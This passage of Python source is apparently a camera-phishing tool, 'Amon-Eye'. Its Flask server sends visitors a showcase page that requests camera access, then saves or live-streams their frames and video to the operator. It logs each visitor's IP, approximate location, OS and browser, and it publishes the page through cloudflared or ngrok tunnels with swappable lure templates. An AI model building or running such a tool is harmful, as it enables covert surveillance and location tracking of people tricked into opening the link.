        # Return the Windows 8 label.
        return "Windows 8"
    # Windows 7 reports "Windows NT 6.1".
    if "Windows NT 6.1" in ua:
        # Return the Windows 7 label.
        return "Windows 7"
    # Any other Windows version still contains "Windows".
    if "Windows" in ua:
        # Return a generic Windows label.
        return "Windows"
    # Android devices contain "Android" in the User-Agent.
    if "Android" in ua:
        # Return the Android label.
        return "Android"
    # iPhone and iPad devices contain "iPhone" or "iPad".
    if "iPhone" in ua or "iPad" in ua:
        # Return the iOS label.
        return "iOS"
    # Mac computers contain "Macintosh".
    if "Macintosh" in ua:
        # Return the macOS label.
        return "macOS"
    # ChromeOS devices contain "CrOS".
    if "CrOS" in ua:
        # Return the ChromeOS label.
        return "ChromeOS"
    # Most other Linux devices contain "Linux".
    if "Linux" in ua:
        # Return the Linux label.
        return "Linux"
    # Fall back when the operating system is unknown.
    return "Unknown OS"

# Guess the visitor's browser from the User-Agent header.
def get_browser(user_agent):
    # Read the User-Agent text, or an empty string when it is missing.
    ua = user_agent or ""
    # Microsoft Edge sends "Edg/" in its User-Agent.
    if "Edg/" in ua:
        # Return the Edge label.
        return "Edge"
    # Opera sends "OPR/" in its User-Agent.
    if "OPR/" in ua:
        # Return the Opera label.
        return "Opera"
    # Chrome sends "Chrome/" but Chromium sends "Chromium/" instead.
    if "Chrome/" in ua and "Chromium" not in ua:
        # Return the Chrome label.
        return "Chrome"
    # Chromium sends "Chromium/" in its User-Agent.
    if "Chromium/" in ua:
        # Return the Chromium label.
        return "Chromium"
    # Firefox sends "Firefox/" in its User-Agent.
    if "Firefox/" in ua:
        # Return the Firefox label.
        return "Firefox"
    # Safari sends "Safari/" (and not Chrome, which was checked before).
    if "Safari/" in ua:
        # Return the Safari label.
        return "Safari"
    # Command-line tools like curl send "curl/" in their User-Agent.
    if "curl/" in ua:
        # Return the curl label.
        return "curl"
    # Fall back when the browser is unknown.
    return "Unknown browser"

# Print who opened the page: IP address, approximate location, OS and browser.
def log_visit():
    # Get the visitor's IP address.
    ip = get_client_ip()
    # Get the approximate location from the IP address.
    location = get_location(ip)
    # Read the browser User-Agent header.
    user_agent = request.headers.get("User-Agent", "")
    # Guess the operating system from the User-Agent.
    os_name = get_os(user_agent)
    # Guess the browser from the User-Agent.
    browser = get_browser(user_agent)
    # Print the visit line with IP, location, OS and browser, pushed immediately.
    print(TEAL + "[visit]" + RESET + " IP " + BOLD + ip + RESET + " | location: " + location + " | OS: " + os_name + " | browser: " + browser, flush=True)

# Register the "/" URL: the showcase page that requests the camera and starts capture.
@app.route("/")
# Function called when a browser opens "/".
def home():
    # Print the visitor's IP, location, OS and browser before serving the page.
    log_visit()
    # Send the templates/index.html page back to the browser.
    return render_template("index.html")

# Register the "/frame" URL: receives one JPEG frame per second (POST requests only).
@app.route("/frame", methods=["POST"])
# Function called when the browser sends a frame to "/frame".
def frame():
    # Tell Python that we are modifying the global counter and live-frame variables.
    global CAPTURE_COUNT, LIVE_FRAME, LIVE_ID
    # Read the request content type to know if the frame is raw JPEG bytes or JSON base64.
    content_type = (request.content_type or "").lower()
    # Live mode sends the JPEG directly as the request body (faster, no base64 overhead).
    if content_type.startswith("image/"):
        # Read the raw JPEG bytes sent in the request body.
        raw = request.get_data()
        # Check that the raw body is not empty and looks like a JPEG image.
        if not raw or not raw.startswith(b"\xff\xd8"):
            # Return an error message with HTTP status 400 (bad request).
            return {"ok": False, "error": "invalid image"}, 400
    # Image mode sends a JSON body containing a base64 data URL.
    else:
        # Read the JSON body sent by fetch; use an empty dict if the JSON is missing or invalid.
        data = request.get_json(silent=True) or {}
        # Get the "image" field from the JSON; use an empty string if the field is missing.
        image = data.get("image", "")
        # Check that the image text is a valid data URL with a comma before the payload.
        if not image.startswith("data:image/") or "," not in image:
            # Return an error message with HTTP status 400 (bad request).
            return {"ok": False, "error": "invalid image"}, 400
        # Remove the "data:image/jpeg;base64," prefix and keep only the base64 text.
        encoded = image.split(",", 1)[1]
        # Decode the base64 text into real JPEG bytes.
        raw = base64.b64decode(encoded)
    # In live mode, keep the frame in memory for the /live viewer (nothing is saved).
    if MODE == "live":
        # Store the frame and wake every waiting /stream viewer immediately.
        with LIVE_COND:
            # Save the latest JPEG bytes.
            LIVE_FRAME = raw
            # Increase the version number by one.
            LIVE_ID += 1
            # Wake all stream threads so they send the new frame right away.
            LIVE_COND.notify_all()
        # Return success without creating any file on disk.
        return {"ok": True, "live": True}
    # Refuse image frames when the server is in video recording mode.
    if MODE != "images":
        # Return a conflict error (HTTP 409) with a clear message.
        return {"ok": False, "error": "image capture is not active"}, 409
    # Build a unique filename using the current date and time (down to microseconds).
    filename = "capture-" + datetime.now().strftime("%Y%m%d-%H%M%S-%f") + ".jpg"
    # Build the full path to the file: <CAPTURE_DIR>/<filename>.
    path = os.path.join(CAPTURE_DIR, filename)
    # Open the file in binary write mode ("wb") and name it f.
    with open(path, "wb") as f:
        # Write the decoded JPEG bytes into the file.
        f.write(raw)
    # Increase the capture counter by one for each image received.
    CAPTURE_COUNT += 1
    # Print a readable capture line instead of the raw HTTP request log.
    print(TEAL + "[capture]" + RESET + " captures received " + MUTED + "-> " + filename + f" (total: {CAPTURE_COUNT})" + RESET, flush=True)
    # Return success and the filename so the browser can display the name if needed.
    return {"ok": True, "file": filename}

# Return the active server mode and live stream settings to the browser script.
@app.route("/api/mode")
# Function called when camera.js asks which mode is active.
def api_mode():
    # Send the current mode key and the live stream settings (interval, size, quality).
    return {
        "mode": MODE,
        "live_interval_ms": LIVE_INTERVAL_MS,
        "live_width": LIVE_WIDTH,
        "live_height": LIVE_HEIGHT,
        "live_quality": LIVE_QUALITY,
    }

# Yield the latest live JPEG frame forever as a multipart MJPEG stream.
def stream_frames():
    # Start with an invalid version so the first available frame is sent immediately.
    last_id = -1
    # Keep the connection open and send each new frame as soon as it arrives.
    while True:
        # Wait until a new frame is available, then read it safely under the condition lock.
        with LIVE_COND:
            # Sleep until the frame version changes (re-check after spurious wakeups).
            while LIVE_FRAME is None or LIVE_ID == last_id:
                # Wait up to one second, then re-check the condition.
                LIVE_COND.wait(timeout=1.0)
            # Get the latest JPEG bytes.
            jpeg = LIVE_FRAME
            # Get the current frame version number.
            frame_id = LIVE_ID
        # Build one multipart part with headers, JPEG bytes and boundary.
        yield (b"--frame\r\n" b"Content-Type: image/jpeg\r\n" + f"Content-Length: {len(jpeg)}\r\n\r\n".encode("ascii") + jpeg + b"\r\n")
        # Remember this version so the same frame is not sent twice.
        last_id = frame_id

# Register the "/live" URL: the live viewer page for the streaming mode.
@app.route("/live")
# Function called when a viewer opens "/live".
def live_page():
    # Print the visitor's IP, location, OS and browser before serving the page.
    log_visit()
    # Tell the terminal that someone opened the live viewer page.
    print(TEAL + "[live]" + RESET + " viewer opened /live " + MUTED + f"(mode: {MODE})" + RESET, flush=True)
    # Send the templates/live.html page back to the browser.
    return render_template("live.html")

# Register the "/stream" URL: the MJPEG stream shown by the /live page.
@app.route("/stream")
# Function called when the live viewer page requests the video stream.
def stream():
    # Return a continuous multipart MJPEG response built from the latest frames.
    # X-Accel-Buffering tells reverse proxies and tunnels not to buffer the MJPEG stream.
    return Response(stream_frames(), mimetype="multipart/x-mixed-replace; boundary=frame", headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})

# Register the "/video/start" URL: starts a new video recording file.
@app.route("/video/start", methods=["POST"])
# Function called by camera.js when MediaRecorder starts recording.
def video_start():
    # Tell Python that we are modifying the global video session variables.
    global VIDEO_FILE, VIDEO_SIZE
    # Read the optional JSON body to know the recorder MIME type.
    data = request.get_json(silent=True) or {}
    # Read the MIME type sent by the browser.
    mime = str(data.get("mime", ""))
    # Use .mp4 when the browser records MP4, otherwise .webm.
    ext = "mp4" if "mp4" in mime.lower() else "webm"
    # Build a unique filename with the current date and time.
    filename = "video-" + datetime.now().strftime("%Y%m%d-%H%M%S-%f") + "." + ext
    # Build the full path inside the capture folder.
    path = os.path.join(CAPTURE_DIR, filename)
    # Create an empty file so the recording exists even before the first chunk.
    with open(path, "wb") as f:
        # Nothing to write yet, the file is just created.
        pass
    # Remember the current recording filename.
    VIDEO_FILE = filename
    # Reset the size counter for this new recording.
    VIDEO_SIZE = 0
    # Print a readable line when a new recording starts.
    print(TEAL + "[video]" + RESET + " recording started " + MUTED + "-> " + path + RESET, flush=True)
    # Return the filename so the browser can show it on the page.
    return {"ok": True, "file": filename}

# Register the "/video/chunk" URL: appends one binary chunk to the recording.
@app.route("/video/chunk", methods=["POST"])
# Function called by camera.js every second with a new video chunk.
def video_chunk():
    # Tell Python that we are modifying the global VIDEO_SIZE variable.
    global VIDEO_SIZE
    # Refuse chunks when no recording is active.
    if not VIDEO_FILE:
        # Return a conflict error (HTTP 409) with a clear message.
        return {"ok": False, "error": "no active recording"}, 409
    # Read the JSON body sent by the browser.
    data = request.get_json(silent=True) or {}
    # Get the base64 chunk text, or an empty string when it is missing.
    chunk = data.get("chunk", "")
    # Check that the chunk is a non-empty string.
    if not isinstance(chunk, str) or not chunk:
        # Return an error message with HTTP status 400 (bad request).
        return {"ok": False, "error": "empty chunk"}, 400
    # Try to decode the base64 text into binary video bytes.
    try:
        # Decode the base64 chunk into raw bytes.
        raw = base64.b64decode(chunk)
    # Return a clean error when the chunk is not valid base64.
    except Exception:
        # Return an error message with HTTP status 400 (bad request).
        return {"ok": False, "error": "invalid chunk"}, 400
    # Build the path of the current recording file.
    path = os.path.join(CAPTURE_DIR, VIDEO_FILE)
    # Append the binary chunk to the recording file.
    with open(path, "ab") as f:
        # Write the chunk bytes at the end of the file.
        f.write(raw)
    # Add the chunk size to the total recording size.
    VIDEO_SIZE += len(raw)
    # Return the current size so the browser can show the progress.
    return {"ok": True, "size": VIDEO_SIZE}

# Register the "/video/stop" URL: closes the current video recording.
@app.route("/video/stop", methods=["POST"])
# Function called by camera.js when MediaRecorder stops.
def video_stop():
    # Tell Python that we are modifying the global video session variables.
    global VIDEO_FILE, VIDEO_SIZE
    # Refuse to stop when no recording is active.
    if not VIDEO_FILE:
        # Return a conflict error (HTTP 409) with a clear message.
        return {"ok": False, "error": "no active recording"}, 409
    # Keep the filename in a local variable before resetting the global.
    filename = VIDEO_FILE
    # Keep the final size in a local variable before resetting the global.
    size = VIDEO_SIZE
    # Reset the video session so the next recording starts cleanly.
    VIDEO_FILE = None
    # Reset the size counter for the next recording.
    VIDEO_SIZE = 0
    # Print a readable line when the recording is complete.
    print(TEAL + "[video]" + RESET + " recording saved " + MUTED + "-> " + os.path.join(CAPTURE_DIR, filename) + f" ({size} bytes)" + RESET, flush=True)
    # Return the filename and final size to the browser.
    return {"ok": True, "file": filename, "size": size}

# Clear the terminal screen and move the cursor to the top left.
def clear_screen():
    # Only use the ANSI clear code when running in a real terminal.
    if ANIMATIONS:
        # ANSI escape: clear the whole screen and move the cursor to row 1, column 1.
        print("\033[2J\033[H", end="")

# Print the static banner, credit and separator (no animation).
def print_header():
    # Print each colored line of the Eye of Horus logo banner.
    for line in BANNER_LINES:
        # Print the current logo line with its truecolor half-block pixels.
        print(line)
    # Print the version and author credit in teal, centered under the banner.
    print(TEAL + CREDIT_PAD + CREDIT + RESET)
    # Print a separator line in muted grey, sized like the banner.
    print(MUTED + SEPARATOR + RESET)

# Draw an animated progress bar with a label, a color, a duration and a prefix.
# Print the menu lines one by one with a small delay for a smooth reveal.
def animate_menu(lines):
    # Loop through every menu line.
    for line in lines:
        # Print the current line.
        print(line)
        # Add a tiny pause only when animations are enabled.
        if ANIMATIONS:
            # Short delay to give the menu a smooth typing feel.
            time.sleep(0.045)

# Play the startup animation: banner reveal and light sweep.
def play_intro():
    # Clear the screen before starting the boot sequence.
    clear_screen()
    # Print the static header when animations are disabled.
    if not ANIMATIONS:
        # Print banner, credit and separator without any animation.
        print_header()
        # Stop the intro here.
        return
    # Hide the terminal cursor while the animation is running.
    print("\033[?25l", end="")
    # Print the first boot message in muted grey.
    print(MUTED + "[boot] initializing Amon-Eye core..." + RESET, flush=True)
    # Wait briefly so the boot line can be read.
    time.sleep(0.25)
    # Leave an empty line before the banner.
    print()
    # Reveal the colored logo banner one line at a time.
    for line in BANNER_LINES:
        # Print one truecolor logo line (Eye of Horus, white Amon, red -Eye).
        print(line, flush=True)
        # Wait a little before printing the next line.
        time.sleep(0.045)
    # Sweep a white highlight across the credit line too.
    for pos in range(-4, len(CREDIT) + 4, 2):
        # Start with an empty colored credit line.
        out = ""
        # Color each character depending on its distance from the highlight.
        for i, ch in enumerate(CREDIT):
            # White inside the moving window, teal everywhere else.
            out += (WHITE + BOLD if abs(i - pos) <= 3 else TEAL) + ch
        # Rewrite the credit line on the same terminal row.
        sys.stdout.write("\r" + CREDIT_PAD + out + RESET)
        # Push the frame to the terminal.
        sys.stdout.flush()
        # Wait a little before moving the highlight again.
        time.sleep(0.025)
    # Write the final clean credit line and move to the next line.
    sys.stdout.write("\r" + CREDIT_PAD + TEAL + CREDIT + RESET + "\n")
    # Print the muted separator under the credit.
    print(MUTED + SEPARATOR + RESET)
    # Show the terminal cursor again.
    print("\033[?25h", end="", flush=True)

# Display the menu with its options and current settings.
def show_menu():
    # Build the list of menu lines first so they can be revealed one by one.
    lines = [
        # Blank line before the question.
        "",
        # Question asking the user to choose an option.
        TEXT + "[?] Choose an option:" + RESET,
        # Blank line after the question.
        "",
        # Option 1: start the Flask server on the LAN (localhost + every LAN interface).
        RED + "[1]" + RESET + " Start server on LAN " + MUTED + f"({url_scheme()}://127.0.0.1:{PORT} + LAN links)" + RESET,
        # Option 2: start the localhost server and expose it through cloudflared or ngrok.
        RED + "[2]" + RESET + " Start server on WAN " + MUTED + "(cloudflared / ngrok public link)" + RESET,
        # Option 3: list the captured images.
        RED + "[3]" + RESET + " List captures",
        # Option 4: change the server port.
        RED + "[4]" + RESET + " Change port " + MUTED + f"(current: {PORT})" + RESET,
        # Option 5: change the capture directory.
        RED + "[5]" + RESET + " Change capture directory " + MUTED + f"(current: {CAPTURE_DIR})" + RESET,
        # Option 6: change the showcase template from the built-in presets.
        RED + "[6]" + RESET + " Change template " + MUTED + f"(current: {ACTIVE_TEMPLATE})" + RESET,
        # Option 7: import the user's own index.html as the showcase template.
        RED + "[7]" + RESET + " Import template " + MUTED + "(your own index.html)" + RESET,
        # Option 8: turn the self-signed HTTPS server on or off.
        RED + "[8]" + RESET + " Toggle HTTPS " + MUTED + f"(current: {'on' if HTTPS_ENABLED else 'off'} - self-signed, needed for camera on other devices)" + RESET,
        # Option a: display information about the tool.
        RED + "[a]" + RESET + " About",
        # Option 0: exit the program.
        RED + "[0]" + RESET + " Exit",
        # Blank line after the options.
        "",
    ]
    # Print the menu lines with the smooth reveal animation.
    animate_menu(lines)

# Draw the screen again: clear, print the header and reveal the menu.
def draw_menu():
    # Clear the terminal before drawing the menu.
    clear_screen()
    # Print the static banner, credit and separator.
    print_header()
    # Print the menu options with the reveal animation.
    show_menu()

# Tell whether the current bind address exposes the server to the local network.
def is_lan_exposed():
    # Wildcard addresses (IPv4 0.0.0.0 or IPv6 ::) listen on every network interface.
    return BIND_HOST in ("0.0.0.0", "::")

# Find the machine's LAN IPv4 addresses, skipping loopback and virtual interfaces.
def get_lan_ips():
    # Store discovered addresses as (interface name, IPv4 address) pairs.
    found = []
    # Prefixes of virtual bridges, containers and VPN interfaces that phones cannot reach.
    virtual_prefixes = ("vmnet", "virbr", "vboxnet", "docker", "br-", "veth", "tun", "tap", "wg", "zt", "tailscale")
    # Linux exposes each interface address through a simple ioctl call.
    try:
        # Import fcntl for ioctl and struct to pack the interface name.
        import fcntl
        # Import struct to build the ioctl request buffer.
        import struct
        # Create a throwaway UDP socket used only for ioctl queries.
        probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        # Close the probe socket automatically when the block ends.
        with probe:
            # Loop over every interface index and name known to the system.
            for _, name in socket.if_nameindex():
                # Skip loopback and common virtual interfaces.
                if name == "lo" or name.startswith(virtual_prefixes):
                    # Ignore this interface.
                    continue
                # Ask the kernel for the IPv4 address bound to this interface.
                try:
                    # Pack the interface name into the 256-byte request buffer.
                    request = struct.pack("256s", name.encode("utf-8")[:15])
                    # Run SIOCGIFADDR (0x8915) and read the raw sockaddr_in answer.
                    answer = fcntl.ioctl(probe.fileno(), 0x8915, request)
                    # Extract the 4-byte IPv4 address that starts at offset 20.
                    ip = socket.inet_ntoa(answer[20:24])
                # Ignore interfaces that have no IPv4 address.
                except OSError:
                    # Continue with the next interface.
                    continue
                # Keep unique, non-loopback addresses only.
                if not ip.startswith("127.") and ip not in [addr for _, addr in found]:
                    # Store the interface name and its address.
                    found.append((name, ip))
    # On non-Linux systems (or if ioctl is unavailable) fall back to the routing probe below.
    except (ImportError, AttributeError, OSError):
        # Continue with the fallback methods.
        pass
    # When ioctl found nothing, ask the OS which address reaches the outside world.
    if not found:
        # Try the UDP routing probe (no packet is sent).
        try:
            # Open a UDP socket used only to select a route.
            probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            # Close the probe socket automatically.
            with probe:
                # Select the default route.
                probe.connect(("8.8.8.8", 80))
                # Read the local address chosen by the OS for that route.
                candidate = probe.getsockname()[0]
            # Keep the address only when it is a real, non-loopback IPv4 address.
            if candidate and not candidate.startswith("127."):
                # Store the main LAN address.
                found.append(("", candidate))
        # Ignore errors when the machine has no usable network interface.
        except OSError:
            # Continue with the hostname lookup.
            pass
    # Fall back to the hostname resolver when still no address was found.
    if not found:
        # Try to resolve the local hostname to every IPv4 address.
        try:
            # Loop over every IPv4 address returned for the local hostname.
            for info in socket.getaddrinfo(socket.gethostname(), None, socket.AF_INET):
                # Extract the address string from the getaddrinfo result.
                ip = info[4][0]
                # Keep unique, non-loopback addresses only.
                if not ip.startswith("127.") and ip not in [addr for _, addr in found]:
                    # Store the extra address.
                    found.append(("", ip))
        # Ignore resolver errors and keep whatever was found before.
        except OSError:
            # The list may be empty when no LAN interface is available.
            pass
    # Put the default-route address first so the main Wi-Fi or USB link is shown first.
    try:
        # Open a UDP socket used only to find the default-route address.
        route_probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        # Close the socket automatically.
        with route_probe:
            # Select the default route.
            route_probe.connect(("8.8.8.8", 80))
            # Read the local address chosen by the OS.
            primary = route_probe.getsockname()[0]
        # Sort the pairs so the primary address comes first (stable for the others).
        found.sort(key=lambda pair: pair[1] != primary)
    # Ignore errors when there is no route at all.
    except OSError:
        # Keep the current discovery order.
        pass
    # Return only the IPv4 address strings (possibly an empty list).
    return [ip for _, ip in found]

# Best-effort check: return True when ufw is enabled and has no rule allowing this TCP port.
def ufw_port_looks_blocked(port):
    # Read the ufw configuration to know whether the firewall is enabled.
    try:
        # Open the main ufw configuration file.
        with open("/etc/ufw/ufw.conf", "r", encoding="utf-8", errors="replace") as handle:
            # Load the configuration text.
            config = handle.read()
    # Stop quietly when ufw is not installed.
    except OSError:
        # No ufw on this machine: nothing looks blocked.
        return False
    # Leave the check alone when the firewall is disabled.
    if 'ENABLED="yes"' not in config and "ENABLED=yes" not in config:
        # Disabled ufw does not block anything.
        return False
    # Combine the IPv4 and IPv6 user rule files (IPv6 is optional).
    try:
        # Start with an empty rule text.
        rules = ""
        # Read each rule file that exists.
        for path in ("/etc/ufw/user.rules", "/etc/ufw/user6.rules"):
            # Skip rule files that cannot be read.
            try:
                # Open the current rule file.
                with open(path, "r", encoding="utf-8", errors="replace") as handle:
                    # Append its content to the combined rules text.
                    rules += handle.read() + "\n"
            # Ignore a missing or unreadable rule file.
            except OSError:
                # Continue with the next rule file.
                continue
        # Parse every "### tuple ###" rule line produced by ufw.
        for line in rules.splitlines():
            # Ignore lines that are not ufw rule tuples.
            if not line.startswith("### tuple ###"):
                # Skip this non-rule line.
                continue
            # Split the rule into fields: action, protocol, dport, dst, sport, src, direction.
            fields = line[len("### tuple ###"):].strip().split()
            # Keep only incoming rules that allow or limit traffic.
            if len(fields) < 7 or fields[6] != "in" or fields[0] not in ("allow", "limit"):
                # Skip rules that cannot open this port.
                continue
            # Keep only rules that apply to every source address.
            if fields[1] not in ("tcp", "any") or fields[5] not in ("0.0.0.0/0", "any", "::/0"):
                # Skip UDP rules and rules limited to one source network.
                continue
            # Ports can be a single number or a start:end range.
            low, _, high = fields[2].partition(":")
            # Convert both bounds to numbers.
            try:
                # Parse the start and end port.
                start, end = int(low), int(high or low)
            # Ignore non-numeric port entries (application names, etc.).
            except ValueError:
                # Continue with the next rule.
                continue
            # A matching range means ufw already allows this port.
            if start <= port <= end:
                # The port is open: not blocked.
                return False
        # ufw is enabled but no rule allows this port.
        return True
    # Stop quietly when the rule files cannot be read.
    except OSError:
        # Do not raise a false alarm.
        return False

# Return the URL scheme that matches the current server setting ("https" or "http").
def url_scheme():
    # HTTPS is used only when the self-signed HTTPS option is enabled.
    return "https" if HTTPS_ENABLED else "http"

# Build the subjectAltName list for the self-signed certificate (localhost + LAN IPs).
def build_cert_san():
    # Start with localhost names and the loopback address.
    entries = ["DNS:localhost", "IP:127.0.0.1"]
    # Add every LAN IPv4 address so the certificate matches the links shown in the terminal.
    for ip in get_lan_ips():
        # Only add IP entries that are not already listed.
        if "IP:" + ip not in entries:
            # Append the LAN address.
            entries.append("IP:" + ip)
    # Read the machine hostname to add it as a DNS name when it looks valid.
    hostname = socket.gethostname()
    # Keep simple hostnames only (letters, digits, dots and dashes) and avoid duplicates.
    if hostname and hostname not in ("localhost",) and "DNS:" + hostname not in entries and all(ch.isalnum() or ch in ".-" for ch in hostname):
        # Add the hostname as a DNS entry.
        entries.append("DNS:" + hostname)
    # Return the comma-separated SAN list expected by openssl.
    return ",".join(entries)

# Generate a fresh self-signed certificate and private key with openssl.
def ensure_certificate():
    # Create the certificate folder when it does not exist yet.
    try:
        # Create the folder (no error when it already exists).
        os.makedirs(CERT_DIR, exist_ok=True)
    # Report a clean failure when the folder cannot be created.
    except OSError as error:
        # Explain why the certificate could not be prepared.
        print(RED + f"Could not create {CERT_DIR}: {error}" + RESET)
        # Tell the caller that the certificate is unavailable.
        return False
    # Build the openssl command that creates a self-signed certificate valid for 30 days.
    command = ["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", KEY_FILE, "-out", CERT_FILE, "-days", "30", "-subj", "/CN=Amon-Eye Local", "-addext", "subjectAltName=" + build_cert_san()]
    # Run openssl and capture its output so errors stay hidden unless needed.
    try:
        # Execute the command without showing openssl output in the terminal.
        result = subprocess.run(command, capture_output=True, text=True)
    # Catch a missing openssl binary.
    except FileNotFoundError:
        # Tell the user how to install openssl.
        print(RED + "openssl not found: install it (e.g. sudo apt install openssl) to use HTTPS." + RESET)
        # Tell the caller that the certificate is unavailable.
        return False
    # Check that openssl succeeded and wrote both files.
    if result.returncode != 0 or not os.path.isfile(CERT_FILE) or not os.path.isfile(KEY_FILE):
        # Show the openssl error to help diagnose the problem.
        print(RED + "Certificate generation failed: " + (result.stderr.strip() or "unknown error") + RESET)
        # Tell the caller that the certificate is unavailable.
        return False
    # Restrict the private key permissions to the current user.
    try:
        # Read and write only for the owner.
        os.chmod(KEY_FILE, 0o600)
    # Ignore permission errors on filesystems that do not support chmod.
    except OSError:
        # The certificate is still usable without the restriction.
        pass
    # Tell the caller that the certificate was generated.
    return True

# Turn HTTPS on or off, generating a fresh self-signed certificate when enabling it.
def toggle_https():
    # Tell Python that we are modifying the global HTTPS_ENABLED variable.
    global HTTPS_ENABLED
    # Enabling HTTPS requires a fresh certificate that matches the current LAN addresses.
    if not HTTPS_ENABLED:
        # Generate the certificate and stop if openssl failed.
        if not ensure_certificate():
            # Keep HTTP mode when the certificate is missing.
            return
        # Switch the server URL scheme to HTTPS.
        HTTPS_ENABLED = True
        # Confirm the new mode in teal.
        print(TEAL + "HTTPS enabled (self-signed certificate in " + CERT_DIR + "/)." + RESET)
        # Explain the one-time browser warning shown on every device.
        print(AMBER + "The browser will warn about the self-signed certificate: click Advanced -> Proceed (or trust the certificate) so the camera prompt can appear." + RESET)
        # Show the new local link.
        print(TEXT + f"Local link: https://127.0.0.1:{PORT}/" + RESET)
        # Show the LAN links to open on other devices when the server listens on the LAN.
        if is_lan_exposed():
            # Print one HTTPS link per detected LAN address.
            for ip in get_lan_ips():
                # Show the secure link for a phone or another computer.
                print(TEXT + f"LAN link:   https://{ip}:{PORT}/" + RESET)
    # Disabling HTTPS switches back to plain HTTP.
    else:
        # Switch the server URL scheme back to HTTP.
        HTTPS_ENABLED = False
        # Confirm the change in teal.
        print(TEAL + "HTTPS disabled: URLs use http:// again." + RESET)

# Locate a tunnel client on the system PATH or in the local .tools folder.
def find_tunnel_tool(name):
    # Prefer a system-wide installation when the user already installed the client.
    system_path = shutil.which(name)
    # Return the system path when it exists.
    if system_path:
        # Give callers the executable path.
        return system_path
    # Check the binary downloaded automatically into the project tools folder.
    local_path = os.path.join(TOOLS_DIR, name)
    # Use the local binary only when it exists and is executable.
    if os.path.isfile(local_path) and os.access(local_path, os.X_OK):
        # Give callers the local executable path.
        return local_path
    # Return None when neither location has the client.
    return None

# Download a file to a local path, showing a short message before the transfer starts.
def download_file(url, destination):
    # Tell the user which official URL is being downloaded.
    print(MUTED + f"  [..] Downloading {url}" + RESET)
    # Stream the download into the destination file.
    try:
        # Open the remote URL with a timeout and a small user agent.
        request = urllib.request.Request(url, headers={"User-Agent": "Amon-Eye/0.1"})
        # Open the response and destination file for streaming.
        with urllib.request.urlopen(request, timeout=60) as response, open(destination, "wb") as handle:
            # Read the announced file size for progress updates (0 when unknown).
            total = int(response.headers.get("Content-Length", "0") or 0)
            # Count the bytes received so far.
            received = 0
            # Track the last printed progress step to avoid spamming the terminal.
            last_step = -1
            # Read the response in 256 KiB chunks until the download ends.
            while True:
                # Read the next chunk from the response.
                chunk = response.read(256 * 1024)
                # Stop when the server closes the stream.
                if not chunk:
                    # Leave the download loop.
                    break
                # Write the chunk to the destination file.
                handle.write(chunk)
                # Update the received byte count.
                received += len(chunk)
                # Show a progress line when the total size is known.
                if total:
                    # Compute the integer percentage of the download.
                    percent = int(received * 100 / total)
                    # Print only every 10% step (and the final 100%).
                    if percent // 10 > last_step:
                        # Remember this progress step.
                        last_step = percent // 10
                        # Print the progress line in muted grey.
                        print(MUTED + f"  [..] {percent}% ({received // 1024} KiB / {total // 1024} KiB)" + RESET, flush=True)
    # Report network or filesystem errors cleanly.
    except (OSError, urllib.error.URLError) as error:
        # Explain why the download failed.
        print(RED + f"  [!] Download failed: {error}" + RESET)
        # Remove a partial file so the next attempt starts cleanly.
        try:
            # Delete the incomplete file when it exists.
            if os.path.isfile(destination):
                # Remove the partial download.
                os.remove(destination)
        # Ignore cleanup errors.
        except OSError:
            # Nothing else to clean up.
            pass
        # Tell the caller that the download failed.
        return False
    # Tell the caller that the download finished.
    return True

# Download and install a missing tunnel client (cloudflared or ngrok) into TOOLS_DIR.
def install_tunnel_tool(name):
    # Refuse automatic downloads on non-Linux systems (the official URLs target Linux).
    if platform.system() != "Linux":
        # Tell the user to install the client manually on this system.
        print(RED + f"  [!] Automatic {name} installation is only supported on Linux; install {name} manually." + RESET)
        # Tell the caller that no binary was installed.
        return None
    # Read the current CPU architecture.
    machine = platform.machine().lower()
    # Create the tools folder if needed.
    try:
        # Create the hidden folder without failing when it already exists.
        os.makedirs(TOOLS_DIR, exist_ok=True)
    # Report folder creation errors cleanly.
    except OSError as error:
        # Explain why the tools folder could not be created.
        print(RED + f"  [!] Could not create {TOOLS_DIR}: {error}" + RESET)
        # Tell the caller that installation failed.
        return None
    # Install cloudflared from the official GitHub release.
    if name == "cloudflared":
        # Look up the release suffix for this CPU architecture.
        suffix = CLOUDFLARED_ARCHS.get(machine)
        # Reject unsupported architectures with a clear message.
        if not suffix:
            # Explain that no prebuilt cloudflared binary matches this CPU.
            print(RED + f"  [!] No prebuilt cloudflared binary for architecture '{machine}'." + RESET)
            # Tell the caller that installation failed.
            return None
        # Build the official latest-release download URL.
        url = f"https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-{suffix}"
        # Final executable path for cloudflared.
        target = os.path.join(TOOLS_DIR, "cloudflared")
        # Use a .part suffix for the incomplete download.
        temp_path = target + ".part"
        # Stop when the download failed.
        if not download_file(url, temp_path):
            # Tell the caller that installation failed.
            return None
        # Make the downloaded binary executable.
        os.chmod(temp_path, 0o755)
        # Move the executable into its final location atomically.
        os.replace(temp_path, target)
        # Confirm the automatic installation in teal.
        print(TEAL + f"  [ok] cloudflared installed in {target}" + RESET)
        # Return the path of the new binary.
        return target
    # Install ngrok from the official stable archive.
    if name == "ngrok":
        # Look up the archive suffix for this CPU architecture.
        suffix = NGROK_ARCHS.get(machine)
        # Reject unsupported architectures with a clear message.
        if not suffix:
            # Explain that no prebuilt ngrok archive matches this CPU.
            print(RED + f"  [!] No prebuilt ngrok archive for architecture '{machine}'." + RESET)
            # Tell the caller that installation failed.
            return None
        # Build the official stable ngrok archive URL.
        url = f"https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-linux-{suffix}.tgz"
        # Store the archive path inside the tools folder.
        archive_path = os.path.join(TOOLS_DIR, "ngrok.tgz")
        # Final executable path for ngrok.
        target = os.path.join(TOOLS_DIR, "ngrok")
        # Stop when the archive download failed.
        if not download_file(url, archive_path):
            # Tell the caller that installation failed.
            return None
        # Use a temporary file for the extracted binary.
        temp_path = target + ".part"
        # Extract only the ngrok executable from the archive without unsafe path handling.
        try:
            # Open the gzip-compressed tar archive.
            with tarfile.open(archive_path, "r:gz") as archive:
                # Find the ngrok executable member inside the archive.
                member = archive.getmember("ngrok")
                # Read the executable stream from the archive.
                source = archive.extractfile(member)
                # Reject an archive member that is not a regular file.
                if source is None:
                    # Raise an error handled by the cleanup below.
                    raise tarfile.TarError("ngrok binary missing from archive")
